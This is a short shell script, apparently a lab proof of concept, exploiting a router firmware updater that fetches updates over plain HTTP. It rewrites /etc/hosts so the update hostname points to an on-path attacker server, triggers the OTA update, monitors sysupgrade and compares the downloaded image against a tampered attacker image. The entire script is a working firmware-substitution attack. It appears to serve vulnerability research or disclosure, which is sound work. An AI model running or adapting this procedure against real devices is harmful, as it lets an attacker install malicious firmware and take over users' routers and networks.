echo "--- [E] OTA check: default URL http://update.snr.systems/update.xml (uci override unset); /etc/hosts pins the name to the on-path lab server"
uci -q get system.@system[0].fwupdate_xml_url; echo "uci fwupdate_xml_url rc=$? (non-zero = unset)"
grep -a -o 'http://update.snr.systems/update.xml' /sbin/fwupdated | head -1
grep -q update.snr.systems /etc/hosts || echo "192.168.1.2 update.snr.systems" >> /etc/hosts; grep update.snr.systems /etc/hosts
ubus call fwupdate check | tr -d '\n\t' | tr -s ' '; echo
echo "--- [H] OTA UPDATE: ubus call fwupdate update (payload fetched over plain HTTP from the on-path server)"
( i=0; s=""; while [ $i -lt 90 ]; do
    st=$(ubus call fwupdate state 2>/dev/null | tr -d '\n\t '); [ "$st" != "$s" ] && echo "[t=$i] fwupdate.state $st" && s="$st"
    ps w | grep -v grep | grep 'sbin/sysupgrade' | sed "s/^/[t=$i] process: /"
    sleep 1; i=$((i+1)); done ) &
sleep 1
ubus -t 400 call fwupdate update '{}' | tr -d '\n\t' | tr -s ' '; echo " (update reply)"
echo "--- OTA payload written by fwupdated:"; ls -l /tmp/fwupdate.bin; md5sum /tmp/fwupdate.bin
echo "--- attacker image (tampered.bin) for comparison:"; md5sum /tmp/tampered.bin
wait
